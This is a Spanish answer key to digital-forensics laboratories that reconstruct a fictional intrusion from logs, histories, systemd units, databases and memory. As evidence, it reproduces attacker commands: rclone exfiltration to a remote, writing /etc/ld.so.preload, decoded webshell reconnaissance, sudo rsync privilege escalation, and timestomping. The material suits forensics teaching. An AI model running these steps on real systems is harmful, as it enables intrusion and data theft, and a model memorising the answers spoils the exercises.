**1. Horas (UTC).** 1806109544 → 27/03/2027 01:05:44 (apertura de sesión); 1806109630 → 01:07:10 (`sudo -i`); 1806109798 → 01:09:58 (intento de apagar la auditoría); 1806109950 → 01:12:30 (creación de `/etc/ld.so.preload`); 1806116103 → 02:55:03 (inicio de la exfiltración). Coinciden con srv-log y con la línea temporal del caso.

**2. Sesión 3911.** La abrió `sshd` (`exe="/usr/sbin/sshd"`) para la cuenta `svc_ansible` (`acct="svc_ansible"`, `auid=1004`), desde 10.20.30.21 (srv-git), a las 01:05:44.

**3. `uid` y `euid`.** `sudo` es un binario setuid root: al ejecutarse, el usuario real (`uid`) sigue siendo el que lo lanza, `svc_ansible` (1004), y el efectivo (`euid`) pasa a ser root (0). Es el momento de la elevación.

**4. Evento 887121.** Intentó deshabilitar la auditoría (`audit_enabled=0`, por ejemplo con `auditctl -e 0`). Falló (`res=no`) porque el estado era 2 (`old=2`): reglas inmutables, que solo cambian reiniciando.

**5. Evento 887163.** La llamada 257 en x86-64 es `openat`. Abrió (y creó, `nametype=CREATE`) `/etc/ld.so.preload` para escritura; `exit=3` es el descriptor devuelto. `comm` es `bash` porque fue la propia shell la que abrió el fichero para una redirección (`echo /usr/lib64/libselinux-mt.so > /etc/ld.so.preload`), sin lanzar ningún programa.

**6. `PROCTITLE`.** Separando por `00` y pasando a ASCII: `dnf-makecache copy /var/cache/dnf/.mk bk:m7-arch/pg --transfers 4 -q`. Es rclone (renombrado) copiando el directorio de trozos al remoto `bk`, contenedor `m7-arch`, prefijo `pg`, con cuatro transferencias simultáneas y en silencio.

**7. `auid` sin asignar.** Porque el proceso no desciende de una sesión de inicio de sesión: lo lanzó la shell hija de la instancia del implante que arrancó systemd, y los procesos de un servicio no heredan ningún `auid`. Los procesos de servicios tienen `auid=unset` (4294967295). Lo registró la regla `exec_root` (toda ejecución con `euid=0`), como indica `key="exec_root"`; la regla `exec_usuarios` no lo habría recogido.

**8. PPID 41902.** Es la shell `sh` hija de la instancia del implante que arrancó systemd (PID 41891) del capítulo 3. A las 02:55, el atacante ya no trabajaba en la sesión SSH (que había cerrado), sino a través del C2: el implante recibía órdenes y las ejecutaba en esa shell.

**9. Escritura desde el implante.** Sí. Las reglas `-w` (vigilancia de ficheros) no filtran por `auid`: registran cualquier escritura o cambio de atributos de `/etc/ld.so.preload`, la haga quien la haga. Aparecería con `auid=unset` y `key="ldpreload"`.

## Laboratorio 12. El historial de deploy en srv-portal

**1. Marcas.** 1805990560 → 25/03/2027 16:02:40 UTC (`git pull` en el portal); 1805990566 → 16:02:46 (`sudo rsync -a` de copia de seguridad del portal, uso legítimo de la regla de sudo); 1805990570 → 16:02:50 (`exit`). Es la actividad del script o del despliegue habitual de Pilar el jueves por la tarde (y casa con la sesión de siete segundos de deploy en srv-git a las 16:02:44, el `git pull` contra el repositorio). 1806096690 → 26/03 21:31:30 (`id`); 1806096780 → 21:33:00 (`sudo -l`); 1806096785 → 21:33:05 (`sudo rsync -e ...`): el atacante, ocho segundos después de entrar.

**2. Sin más órdenes.** Porque la última orden lanzó una shell de root (`sh`) dentro de la shell de deploy. Todo lo que el atacante escribió después lo escribió en esa `sh`, que no guarda historial (y, aunque fuera bash, sería el historial de root, no el de deploy). Cuando cerró la `sh` y después la sesión de deploy, bash de deploy escribió en el fichero solo las órdenes de su propia shell.

**3. `mtime` y `atime`.** `mtime` (27/03 00:12:29) es el momento en que bash escribió el historial al terminar la sesión de deploy: coincide al segundo con el cierre de sesión (registro de tipo 8 de `wtmp`, srv-log). El `atime` (26/03 21:53:02) es una lectura del fichero durante la sesión: el atacante leyendo el historial de deploy en busca de pistas (aparece en la línea temporal del capítulo 7).

**4. `sudo -l`.** Lista los permisos de sudo del usuario. El atacante comprobó qué podía ejecutar como root con deploy y encontró la regla `NOPASSWD: /usr/bin/rsync`, que explotó cinco segundos después.

**5. Root.** 02/02/2027 03:05:12 UTC `apt update && apt upgrade -y` y 03:11:38 `reboot`. Encaja con el journal (el arranque vigente es del 2 de febrero, capítulo 9) y con el superbloque (último montaje el 02/02/2027 a las 03:15:40, capítulo 5): un mantenimiento con reinicio. El `mtime` del fichero, 03:11:39, es la escritura del historial al cerrarse la shell por el reinicio.

**6. Nada del atacante en el historial de root.** a) Usó `sh`, no bash, y `sh` (dash en Ubuntu) no guarda historial. b) Gran parte del trabajo lo hizo desde el implante, con shells no interactivas. c) Además, la línea temporal y los registros muestran `unset HISTFILE` y el borrado de rastros el domingo. Cualquiera de las dos primeras basta.

**7. `.viminfo`.** 1779274820 → 20/05/2026 11:00:20 UTC. El usuario deploy (alguien con su cuenta, probablemente Pilar) editó `db.php` con vim. No tiene relación con el ataque: es de diez meses antes. Pero apoya que fue Pilar quien puso en `db.php` la misma contraseña que la de deploy.

## Laboratorio 13. Huellas y destinos

**1. `from=`.** La clave de Ansible solo se acepta si la conexión viene de 10.20.30.21 (srv-git) o de 10.20.10.44 (el puesto de Pilar). No impidió el ataque porque el atacante usó la clave precisamente desde srv-git, una IP permitida. La restricción protege contra el robo de la clave para usarla desde fuera, no contra quien controla el equipo autorizado.

**2. Clave de Pilar.** No. Hay que buscar su huella (`SHA256:R4o1vXc8...`) en los registros de `sshd` de srv-plm (local, srv-log y journal): cada `Accepted publickey` de svc_ansible lleva la huella de la clave usada. Si en el periodo del ataque solo aparece la de Ansible, la de Pilar no se usó. Con `LogLevel VERBOSE` se verían también las claves ofrecidas y rechazadas.

**3. Destinos.** Dos líneas, dos destinos: línea 1, `gitea.moncayo-vi.example` (el propio Gitea, por su nombre, usado por el despliegue); línea 2, 10.20.30.40 (srv-plm). La segunda es la añadida durante el ataque (es la última del fichero y corresponde al `ssh ... svc_ansible@10.20.30.40` del historial). Está porque `StrictHostKeyChecking=no` evita la pregunta pero sigue guardando la clave del servidor nuevo en `known_hosts`; para no dejarla, el atacante tendría que haber usado también `UserKnownHostsFile=/dev/null`.

**4. 10.20.30.21.** Es la IP del propio srv-git. Deploy nunca se conectó a sí mismo por IP (sí por nombre, `gitea.moncayo-vi.example`). `ssh-keygen -F` busca la cadena exacta con la que se guardó la entrada; si se guardó por nombre, no la encuentra por IP (salvo que se guardaran ambos, lo que ocurre con `CheckHostIP yes`, desactivado por defecto en versiones recientes).

**5. Configuración.** En srv-mes, `PermitRootLogin yes` y `PasswordAuthentication yes` permitieron entrar como root directamente con la contraseña sacada del Vault; en srv-plm el atacante tuvo que usar una clave de un usuario sin privilegios y después `sudo`. `LogLevel VERBOSE` registra las huellas de las claves ofrecidas (también las rechazadas), útil para saber qué claves probó el atacante y para atribuir con más seguridad.

**6. Clave `ansible@moncayo-vi`.** Eliminarla de `authorized_keys` en la contención, buscar su huella y su clave pública en todos los servidores de Moncayo (no solo en los registros, también en todos los `authorized_keys`) y compartirla como indicador de compromiso con INCIBE-CERT, el proveedor del MES y otras empresas del sector: identifica al actor.

**7. Reenvío del agente.** En srv-portal: variables `SSH_AUTH_SOCK` en el entorno de los procesos de la sesión (en `/proc/PID/environ` o en la memoria), sockets `/tmp/ssh-*/agent.*`, conexiones `ssh` salientes de root usando ese socket. En el cliente original (el equipo del atacante) no habría acceso. En los destinos, inicios de sesión con la huella de una clave del usuario original (no de deploy). Y la opción `AllowAgentForwarding` en `sshd_config`.

## Laboratorio 14. El registro de accesos del viernes

**1. Duración.** Las horas llevan `+0100`: 22:12:55 local = 21:12:55 UTC; 22:29:51 local = 21:29:51 UTC. 16 minutos y 56 segundos de actividad web.

**2. Órdenes.** `aWQ=` → `id` (con qué usuario se ejecuta: `www-data`); `dW5hbWUgLWE=` → `uname -a` (núcleo y sistema); `Y2F0IC9ldGMvcGFzc3dk` → `cat /etc/passwd` (usuarios y shells: descubre `deploy` y `pilar`); `bHMgLWxhIC9ob21l` → `ls -la /home` (directorios personales); `c3MgLXRsbnA=` → `ss -tlnp` (servicios escuchando: SSH en el 22); `d2hpY2ggY3VybCB3Z2V0IHB5dGhvbjM=` → `which curl wget python3` (herramientas disponibles para descargar); `Z3JlcCAt...` → `grep -r password /var/www/proveedores/config` (busca contraseñas en la configuración); `Y2F0IC92YXIv...` → `cat /var/www/proveedores/config/db.php` (lee la configuración de la base de datos).

**3. `grep` vacío.** `grep` distingue mayúsculas y minúsculas: si `db.php` define la contraseña como `DB_PASS` o `'pass' =>`, la cadena `password` no aparece y `grep` no devuelve nada (0 bytes). El atacante, al no encontrar nada, leyó el fichero entero 28 segundos después con `cat`.

**4. 612 bytes.** Es exactamente el tamaño de `db.php` (612 bytes en la línea temporal) y su `atime` es 21:24:18 UTC, el mismo segundo que la petición (22:24:18 +0100). El registro web y el sistema de ficheros cuentan lo mismo: la webshell leyó el fichero completo.

**5. Última orden.** `ZXhpdA==` → `exit`. En una webshell no tiene efecto (cada petición lanza una shell nueva), por eso devuelve 0 bytes: es la costumbre de quien cierra una sesión o la señal de fin de su script. No termina la actividad: a las 21:31:22 UTC, un minuto y medio después, la misma IP entra por SSH como deploy con la contraseña sacada de `db.php`.

**6. Configuración.** El bloque `location ~ \.php$` pasa a PHP-FPM cualquier ruta que termine en `.php`, incluidas las de `/proveedores/uploads/`; el bloque de `uploads` solo desactiva el listado. Corrección: guardar las subidas fuera de la raíz web y servirlas con un script que las entregue como descarga, o, como mínimo, denegar la ejecución en el directorio (`location ~ ^/proveedores/uploads/.*\.php$ { deny all; }` antes del bloque de PHP, o `location ^~ /proveedores/uploads/ { ... }` sin `fastcgi_pass`), además de validar la extensión final, renombrar los ficheros y comprobar el tipo real.

**7. Agentes de usuario.** La navegación (login, panel, subida) se hace con un Chrome 133 normal; la webshell se maneja con `python-requests/2.32.3`. El atacante entró a mano con un navegador, subió el fichero y después pasó a un script que enviaba órdenes y recogía respuestas: trabajo semiautomatizado, con herramientas propias.

## Laboratorio 15. Lo que el atacante tocó y lo que no

**1. Binarios.** Según `dpkg --verify`, no: solo aparecen ficheros de configuración (marcados con `c`) y una página por defecto de nginx. Pero dpkg compara con sus propios ficheros `.md5sums`, que root puede modificar. Para estar más seguro: comparar los binarios críticos (`ps`, `ls`, `ss`, `find`, `sshd`, `sudo`, bibliotecas de `libc`, `libpam`, módulos PAM) con los de los paquetes `.deb` originales descargados del repositorio de Ubuntu (firmados) para las mismas versiones, y buscar ficheros sin dueño en los directorios del sistema.

**2. `index.html`.** No, en principio: es la página de bienvenida de nginx, que los administradores suelen sobrescribir. Hay que mirar su contenido y su `crtime`/`mtime`; si se modificó al instalar el portal (2025-2026), es normal. Un cambio durante el ataque sería un *defacement*, que aquí no hubo.

**3. Capacidades y SUID.** Las tres capacidades son las habituales de Ubuntu (`ping` y `mtr-packet` con `cap_net_raw`; el ayudante de PTP de GStreamer). Ningún SUID nuevo. El atacante no dejó en srv-portal puertas traseras de escalada basadas en permisos: no las necesitaba, porque dejó una clave de root en `authorized_keys`, un servicio y una tarea de cron que ejecutaban el implante como root.

**4. `20-agencia`.** La regla permite ejecutar un script concreto con un intérprete concreto como un usuario menos privilegiado (`www-data`), lo que no da root. Sería una vía de escalada (hacia `www-data`, y desde ahí lo que pueda hacer `www-data`) si el usuario `agencia` pudiera modificar `cache_clear.php` o algún fichero que este incluya, o si el script aceptara argumentos que permitieran ejecutar código. Hay que comprobar los permisos del script y de su directorio.

**5. `10-deploy`.** `rsync` admite una opción para elegir el programa con el que se conecta a la máquina remota; si se le indica una shell, `rsync` la ejecuta, y como `rsync` corre como root por `sudo`, la shell es de root. Por tanto, la regla da a deploy la capacidad de ejecutar cualquier cosa como root. Sustitución: un script propiedad de root, no modificable por deploy, que haga exactamente la copia necesaria con argumentos fijos (`deploy ALL=(root) NOPASSWD: /usr/local/sbin/desplegar_portal.sh`), o mejor, cambiar los permisos del destino para que deploy no necesite root.

**6. Implante.** Escrito en Go (`go1.22.5`, `Go BuildID`), enlazado estáticamente y sin símbolos (`stripped`): no depende de las bibliotecas del sistema y es difícil de analizar. Se comunica con `cdn-telemetria.example` en la ruta `/api/v1/sync`, con un agente de usuario que imita a un agente de telemetría. Usa `/dev/shm/.kw.lock` como fichero de bloqueo (para no ejecutarse dos veces) y se disfraza con el nombre de proceso `[kworker/u8:3-events]`. La presencia de `/bin/sh` sugiere que lanza una shell para ejecutar órdenes.

**7. `ldd`.** `ldd` funciona en muchas versiones cargando el binario con el enlazador dinámico y pidiéndole que liste las dependencias, lo que en ciertas condiciones ejecuta código del propio binario: no debe usarse con ficheros sospechosos. Además, aquí no serviría de nada: el binario es estático y no tiene dependencias dinámicas (`readelf -d` lo confirmaría sin riesgo).

## Laboratorio 16. Separar el grano de la paja en `/etc/systemd`

**1. Unidades.** Legítimas: `plm-vault.service` y su enlace (servicio de la bóveda, creado en junio de 2025 durante la instalación, con un usuario de servicio y un binario en `/opt/plm`); el enlace de `auditd.service` (habilitación hecha al instalar el sistema); el enlace del temporizador `dnf-makecache.timer` (del paquete dnf, habilitado en la instalación); `nginx.service.d/override.conf` (ajuste de límites de ficheros, de febrero de 2026). Persistencia: `dnf-makecache-helper.service` y su enlace, creados el 27/03/2027 durante la sesión del atacante, que ejecutan el implante de `/var/tmp/.font-unix/` con reinicio automático.

**2. Sin paquete.** Los enlaces de habilitación y los ficheros de `/etc/systemd/system/` los crea `systemctl enable` o el administrador; no forman parte de ningún paquete aunque apunten a unidades que sí lo son. Por eso, en este directorio, «sin paquete» no es sospechoso por sí mismo; hay que mirar fechas y contenido.

**3. Cuatro segundos.** El fichero se creó a las 01:14:05 y el enlace a las 01:14:09: el atacante escribió la unidad y, cuatro segundos después, ejecutó `systemctl enable --now dnf-makecache-helper.service` (auditd registró ese `systemctl` a las 01:14:09, capítulo 11), que crea el enlace y arranca el servicio.

**4. Disfraz.** En Rocky existe un `dnf-makecache.service` y un `dnf-makecache.timer` legítimos, que todo administrador ha visto en `systemctl list-units`. Un `dnf-makecache-helper` pasa por un componente más. Se distingue porque no pertenece a ningún paquete (la unidad legítima está en `/usr/lib/systemd/system/` y es del paquete `dnf`), por su `ExecStart` (un binario en `/var/tmp`, en lugar de `/usr/bin/dnf makecache --timer`), por su fecha de creación y por `Restart=always`, impropio de una tarea periódica.

**5. `override.conf` de nginx.** No: solo sube el límite de ficheros abiertos, un ajuste habitual. Preocuparía si añadiera `ExecStartPre=`, `ExecStartPost=`, `ExecStart=` (vaciando y redefiniendo el original), `Environment=LD_PRELOAD=...` o un `User=root` que antes no estaba.

**6. Otras comprobaciones.** Tablas de cron (`/etc/crontab`, `/etc/cron.d`, `/var/spool/cron/*`, directorios periódicos), `at`, `authorized_keys` de todos los usuarios con shell, `sshd_config`, `/etc/ld.so.preload` (ya encontrado) y `/etc/ld.so.conf.d`, módulos PAM y ficheros de `/etc/pam.d`, módulos del núcleo de arranque, scripts de `/etc/profile.d` y de los directorios personales, `rc.local`, generadores de systemd, unidades de usuario y `linger`, ganchos de dnf, reglas de udev. Todo ello cruzado con la línea temporal de la ventana del ataque.

**7. Journal.** Cada vez que el proceso muera, systemd registrará algo como `dnf-makecache-helper.service: Main process exited, code=killed, status=9/KILL`, después `Scheduled restart job, restart counter is at N` a los 45 segundos y `Started dnf-makecache-helper.service - dnf makecache helper`, con un `INVOCATION_ID` nuevo cada vez.

## Laboratorio 17. ¿Usuario o núcleo?

**1. `cat` frente a `ls`.** La biblioteca solo intercepta `readdir`/`readdir64`, que sirven para listar directorios. `cat` no lista nada: abre el fichero por su ruta con `open` y lo lee, así que ve el contenido real. `ls` sí recorre el directorio con `readdir`, y la biblioteca le quita la entrada `libselinux-mt.so`. BusyBox, estático, no carga la biblioteca y la ve.

**2. `/proc/1/maps`.** El proceso 1 es systemd, un programa dinámico como casi todos. El enlazador lee `/etc/ld.so.preload` al arrancar cualquier programa dinámico y carga la biblioteca; systemd la tiene porque se ha reexecutado (o el sistema ha arrancado) después de crearse el fichero. La biblioteca oculta entradas de directorios, no líneas de ficheros: `grep` abre `/proc/1/maps` directamente y la ve. Es una de las comprobaciones más rápidas en vivo.

**3. 112 frente a 183.** No, por sí solo. `/proc/modules` lista solo los módulos cargables; `/sys/module` incluye además los componentes integrados en el núcleo que exponen parámetros (por ejemplo `kernel`, `printk`, `vt`, `keyboard`). La diferencia es normal. El indicio sería un módulo presente en `/sys/module` con subdirectorio `sections` o `refcnt` (propio de los cargables) que no aparezca en `/proc/modules`. Hay que compararlos por nombre, no por recuento.

**4. Rootkit de usuario.** `tainted` es 0 (ningún módulo sin firmar ni fuera del árbol); existe `/etc/ld.so.preload` y apunta a una biblioteca sin paquete; la biblioteca está mapeada en los procesos dinámicos; los binarios estáticos (BusyBox) ven lo que los dinámicos no ven, lo que no ocurriría con un rootkit de núcleo; y el análisis estático de la biblioteca muestra que intercepta `readdir`. La memoria lo confirmará en el capítulo 21.

**5. 12288.** 12288 = 4096 + 8192: bit 12 (`O`, módulo fuera del árbol del núcleo, *out-of-tree*) y bit 13 (`E`, módulo sin firmar). Alguien cargó un módulo que no viene con la distribución y no está firmado.

**6. Módulo invisible.** Un módulo que se cargó (los mensajes de `dmesg` lo prueban) y no aparece ni en `/proc/modules` ni en `/sys/module` se ha ocultado a sí mismo, comportamiento típico de un rootkit de núcleo (también es posible que se descargara, pero eso dejaría el núcleo contaminado y no explicaría nada; hay que comprobarlo). Que `ps` y BusyBox coincidan no descarta procesos ocultos: un rootkit de núcleo filtra el propio `/proc`, y BusyBox lo lee igual que `ps`. Ambos ven la misma mentira.

**7. Siguiente paso.** Adquirir la memoria con una herramienta que no dependa del sistema de ficheros del servidor (AVML desde el kit externo) y analizarla fuera con Volatility (`linux.check_modules`, `linux.hidden_modules`, `linux.check_syscall`, `linux.pslist` frente a `linux.psscan`), y después la imagen de disco desde otra máquina, buscando el `.ko` y su mecanismo de carga (`/etc/modules-load.d`, unidades, initramfs). rkhunter se ejecutaría sobre el sistema comprometido, cuyo núcleo responde a todas sus preguntas, y solo reconoce rootkits con firma conocida: un resultado limpio no probaría nada.

## Laboratorio 18. Reconstruir un contenedor que se borró

**1. Dos contenedores.** El primero, con la interfaz `veth41a9c02`, vivió de 03:17:02 a 03:17:40 (38 segundos). El segundo, `veth5b7d8e1`, de 03:17:41 a 03:52:18 (34 minutos y 37 segundos). Ambos usaron el puerto 3 del puente, que quedó libre al morir el primero.

**2. Imagen.** `ubuntu:24.04`, descargada a las 03:17:00, dos segundos antes del primer contenedor; las imágenes `maven` y `node` son de los trabajos legítimos y llevan ahí desde el 2 de mayo. `lastUpdated` indica cuándo se descargó la imagen o se movió su etiqueta: aquí, que no existía en la máquina hasta que el primer `docker run` la pidió. Con mayor probabilidad, los dos contenedores usaron esa imagen (el segundo pudo usar otra ya presente; habría que confirmarlo con los registros de `dockerd`).

**3. `docker ps -a` vacío.** Los contenedores se lanzaron con `--rm` (o se borraron después con `docker rm`), así que Docker eliminó su directorio en `containers/` y su capa de escritura.

**4. Qué hizo.** Entró por SSH como `jenkins` a las 03:16:51, fuera del horario y del método habituales. A las 03:18:27 apareció `/etc/sudoers.d/zz-ci`, que da a `jenkins` root sin contraseña. Esa escritura en un fichero de root es imposible para `jenkins` directamente, pero no para un contenedor que monte `/` del anfitrión. El fichero se creó 47 segundos después de que muriera el primer contenedor y durante la vida del segundo. Lo más probable: el primer contenedor fue una prueba o un intento fallido (38 segundos), y el segundo, la shell `chroot` con la que escribió el fichero y siguió trabajando 34 minutos. La sesión SSH se cierra a las 03:52:30, doce segundos después de morir el segundo contenedor.

**5. Orden alfabético.** `sudo` lee los ficheros de `/etc/sudoers.d/` en orden léxico y, cuando varias reglas coinciden, la **última** gana. Un nombre que empieza por `zz` se lee el último y prevalece sobre reglas más restrictivas para el mismo usuario. Además, pasa desapercibido al final de un listado.

**6. Fuentes.** El registro de `dockerd` y `containerd` en el journal (identificador del contenedor, imagen); el historial de `jenkins` (`~/.bash_history`) y el de `root` del anfitrión (si usó `chroot`); la línea temporal del sistema de ficheros del anfitrión entre 03:17:41 y 03:52:18 (ficheros creados, modificados, `atime` de binarios); el espacio libre del sistema de ficheros donde estaba `/var/lib/docker/overlay2` (restos de `config.v2.json` y de la capa de escritura); auditd si existe; los registros de red del cortafuegos (descarga de la imagen, conexiones del contenedor); la memoria, si la sesión siguiera activa.

**7. Configuración.** Usar Docker en modo *rootless* para el usuario de CI, o Podman sin privilegios, de forma que el demonio corra con el usuario y no con root; alternativamente, sacar a `jenkins` del grupo `docker` y lanzar los trabajos a través de un servicio intermedio que solo permita imágenes y opciones aprobadas (sin montajes del anfitrión ni `--privileged`), o ejecutar los trabajos en agentes efímeros aislados. Y, en todo caso, reglas de auditd sobre `/var/run/docker.sock` y vigilancia de `/etc/sudoers.d/`.

## Laboratorio 19. El registro, el WAL y las tuplas muertas

**1. UTC.** El 31 de octubre de 2027 es el último domingo de octubre: a las 03:00 CEST (01:00 UTC) los relojes vuelven a las 02:00 CET. `UPDATE` a las 02:41:33 CEST = 00:41:33 UTC. `SELECT` a las 02:21:02 CET = 01:21:02 UTC. `DELETE` a las 02:21:30 CET = 01:21:30 UTC.

**2. Orden real.** No: el `DELETE` es 40 minutos posterior al `UPDATE`. La hora local entre 02:00 y 03:00 se repite esa noche, una vez en CEST y otra en CET, y solo el sufijo de zona las distingue. Desconexión de la primera sesión: 02:42:10 CEST = 00:42:10 UTC; conexión de la segunda: 02:20:44 CET = 01:20:44 UTC. Pasaron 38 minutos y 34 segundos. Ordenar por la columna de hora local sin la zona invertiría los hechos.

**3. `host=10.1.4.77`.** La conexión llegó por red desde esa máquina, no por el socket local del servidor. El atacante no estaba en el servidor de base de datos sino en `10.1.4.77` (otro equipo comprometido o un equipo de la red), lo que amplía el alcance: hay que investigar esa máquina, y `pg_hba.conf` permitió la conexión. En srv-mes, `[local]` indicaba que `psql` se ejecutó en el propio servidor.

**4. El `SELECT`.** Consulta las últimas cinco filas de `log_cambios` para localizar la que delata su cambio y obtener su `id` (88231), que borra a continuación. Muestra intención y conocimiento de la aplicación: no es un error, es la eliminación deliberada de la auditoría. El `SELECT` solo aparece porque esta base de datos registra todas las sentencias (`log_statement = 'all'`); con `mod`, como en srv-mes, no habría quedado.

**5. Misma fila.** Sí: la transacción 7710204 insertó una tupla en el bloque 940, posición 61, de la relación 17020 (`log_cambios`), y la 7711588 borró precisamente la tupla de la posición 61 del bloque 940. La fila borrada es la de auditoría que el propio `UPDATE` (o su disparador) creó. Con mucha probabilidad, `id=88231`.

**6. Recuperación.** Para `stock_minimo`, sí, en principio: su último autovacuum es del 29 de octubre, anterior al cambio, así que la tupla antigua (posición 3 del bloque 0, con `t_xmax` 7710204) debería seguir en la página con el valor anterior. Para `log_cambios`, depende de cuándo se copió la base de datos: autovacuum pasó el 1 de noviembre a las 04:12, después del borrado, y habrá marcado como libre el espacio de esa tupla; aunque el contenido puede persistir hasta que se reutilice el hueco, `heap_page_items` ya no la mostrará con sus datos tras el vaciado. Si la copia es posterior, hay que buscar en otras fuentes.

**7. Alternativas.** El propio WAL: el registro `INSERT` de la transacción 7710204 contiene la tupla completa si fue la primera modificación de la página tras un punto de control (imagen de página completa) o, en cualquier caso, los datos de la tupla insertada, que pueden decodificarse; las copias de seguridad (volcados o copias físicas anteriores al borrado); el WAL archivado en otro servidor; el registro del servidor (que conserva el texto del `UPDATE` y, por tanto, el valor nuevo, aunque no el antiguo); las réplicas; y los registros de la aplicación.

## Laboratorio 20. Diez anomalías

**1. Clasificación.**
- (A) Historial redirigido a `/dev/null` para que nunca se guarde: destruir (evitar que se cree). Fecha del enlace: 03/07 22:41.
- (B) Proceso disfrazado de hilo del núcleo y ejecutado desde memoria (`memfd`), sin fichero en disco: ocultar y engañar.
- (C) `auth.log` editado con una herramienta que crea un fichero nuevo (`sed -i` o similar): alterar.
- (D) Manipulación del reloj del sistema (salto atrás): alterar.
- (E) *Timestomping* con escritura directa en el inodo: alterar.
- (F) Entrada de CRON falsa escrita con `logger`: engañar.
- (G) El `auth.log.1` borrado sigue abierto por rsyslog: destruir (intento), recuperable.
- (H) Historial de `svc_web` vaciado a las 23:58:10: destruir.
- (I) auditd detenido a las 22:44:51: desactivar defensas.
- (J) Uso de `shred` a las 23:55:40 (por el `atime`): destruir.

**2. Proceso 2231.** Su PPID es 1 (los hilos del núcleo cuelgan de `kthreadd`, PID 2); tiene ejecutable (`/proc/2231/exe` apunta a un `memfd` borrado; un hilo del núcleo no tiene ninguno); y, aunque no se muestra, tendría mapas de memoria de usuario (`/proc/2231/maps` no vacío). Inmediatamente: copiar el ejecutable desde memoria (`cp /proc/2231/exe /mnt/kit/out/2231.exe`, con hash), guardar `maps`, `environ`, `cmdline`, `fd` y conexiones, y adquirir la RAM completa antes de que el proceso termine o el sistema se reinicie. Es el único sitio donde existe.

**3. Inodo nuevo.** `syslog` y `kern.log` nacieron con la rotación del 29 de junio y tienen inodos cercanos (262311, 262318); `auth.log` nació el 3 de julio a las 22:47:15 con un inodo muy distinto (262907): el fichero original se sustituyó por otro nuevo. Es la firma de `sed -i` (o de un editor que guarda en un fichero nuevo y renombra). Hora probable de la edición: 22:47:15, tres minutos después de detener auditd.

**4. (C) + (G).** El `auth.log.1` borrado sigue abierto por rsyslog (descriptor 9, inodo 262904, 1 MiB). Mientras el proceso viva, su contenido se puede copiar desde `/proc/801/fd/9`. Y como el `auth.log` actual se reemplazó por uno nuevo, cabe que rsyslog siga escribiendo en el inodo del `auth.log` original (si no se reinició ni recibió la señal de reapertura): conviene revisar todos los descriptores de rsyslog con `ls -l /proc/801/fd/` y copiar los que apunten a ficheros borrados. Sin reiniciar nada.

**5. Reloj.** A las 01:02:20, timesyncd detecta que el reloj ha saltado hacia atrás y lo restaura. Lo probable es que el atacante cambiara la hora del sistema (con `date -s` o `timedatectl`) en algún momento posterior a las 22:39 a una fecha pasada, para que sus acciones quedaran con marcas antiguas, y que el salto se corrigiera a las 01:02:20 (al reiniciar timesyncd o en una nueva sincronización). Los ficheros creados o modificados mientras el reloj estuvo atrasado tienen todas sus marcas (incluidas `ctime` y `crtime`) en la fecha falsa: hay que buscar marcas antiguas en inodos con números recientes y contrastar con el reloj monotónico del journal y con el servidor central de registros, que tiene su propio reloj.

**6. (E).** Un `ctime` igual a cero es imposible en un fichero real: el núcleo siempre lo fija al crear o modificar el inodo. Además, todas las marcas son idénticas y sus nanosegundos son cero, algo que en ext4 con inodos de 256 bytes no ocurre de forma natural. Indica la escritura directa del inodo con una herramienta como `debugfs -w` (`set_inode_field`), probablemente con un error en el campo `ctime`. El número de inodo y su posición respecto a los ficheros vecinos ayudarán a fecharlo de verdad.

**7. Secuencia (UTC, 3 y 4 de julio).** 22:41 historial de root redirigido a `/dev/null` (A); 22:44:51 auditd detenido (I); 22:47:15 edición de `auth.log` (C); a partir de 23:00 entrada falsa de CRON (F, hora exacta en el journal); entre las 22:39 y las 01:02, manipulación del reloj (D); 23:55:40 uso de `shred` (J); 23:58:10 vaciado del historial de `svc_web` (H); 04/07 08:10 o antes, proceso `memfd` disfrazado en ejecución (B; la hora de `/proc` solo indica cuándo se consultó). La marca de (E) es falsa y no se puede ordenar sin más análisis. La secuencia es la de un atacante que primero ciega las defensas (historial, auditd), luego limpia los registros y, al final, destruye ficheros y deja un implante solo en memoria.

## Laboratorio 21. La memoria de srv-portal

**1. Manual y servicio.** El 48377, creado a las 21:36:50 del viernes 26, es el lanzado a mano: coincide con la creación del binario `kworkerd` (21:36:50, capítulo 5) y el atacante lo ejecutó en cuanto lo descargó. El 48431, creado a las 21:38:12, es el que arrancó systemd al habilitar `systemd-tmpfiles-sync.service`: coincide con la hora de creación de la unidad y lo confirma su `INVOCATION_ID`. Ambos se disfrazan de hilo del núcleo, pero tienen PPID 1 en lugar de 2.

**2. Shell del C2.** El domingo a las 02:10:31, por orden del C2, el implante del servicio (48431) abrió una shell `sh` de root (50087). Desde ella el atacante ejecutó la limpieza antiforense: entre otras, a las 02:12:40, `journalctl --rotate` y `--vacuum-time=1s` (PID 50112, hijo de 50087), que por eso aparece en el journal nuevo dentro de la unidad `systemd-tmpfiles-sync.service`, el grupo de control del servicio que lanzó la shell. La shell nunca se cerró. Para los restos de 50112 y de las demás órdenes ya terminadas: `linux.psscan.PsScan`, que busca estructuras de procesos en toda la memoria, incluidas las de procesos que ya no están en la lista de tareas.

**3. `INVOCATION_ID`.** Identifica la ejecución concreta de la unidad que lanzó el proceso. En el journal (o en el fragmento recuperado del espacio libre), `journalctl _SYSTEMD_INVOCATION_ID=2b9d7e04c1f84a6a8e3d5f0c9a1b7e62` o `INVOCATION_ID=` devuelve los mensajes de esa ejecución: el arranque del servicio, sus reinicios y lo que escribieran sus procesos (como el `logger` del lunes 29).

**4. Ejecutable abierto.** Mientras el proceso tenga el fichero abierto, su inodo sigue vivo aunque se borre del directorio. Con la memoria, se puede reconstruir el contenido desde el caché de páginas (`linux.pagecache.Files` / `InodePages`) o desde las regiones proyectadas del proceso (`linux.elfs.Elfs --dump`). En vivo, desde `/proc/48377/fd/7` o `/proc/48377/exe`.

**5. Sin historial.** `linux.bash` busca el historial en la memoria de procesos `bash` vivos. La shell del atacante era `sh` lanzada por el implante de forma no interactiva: no guarda historial. (En Ubuntu `sh` es `dash`, que no tiene historial en modo no interactivo.) Las órdenes deben reconstruirse por sus efectos, por los procesos hijos que encuentre `psscan` y por la memoria del implante.

**6. `rwx` en PHP-FPM.** No necesariamente. OPcache JIT de PHP 8 reserva una región anónima con permisos de lectura, escritura y ejecución para el código que compila en tiempo de ejecución, y aparece en el proceso maestro y en todos sus trabajadores en la misma dirección (heredada al bifurcarse). Comprobaría la configuración de OPcache (`opcache.jit`, `opcache.jit_buffer_size`) en `php.ini`, que el tamaño de la región coincide con `jit_buffer_size` (aquí 64 KiB) y que aparece en todos los trabajadores y no solo en el que atendió a la webshell. Volcaría la región y buscaría cadenas o código anómalo.

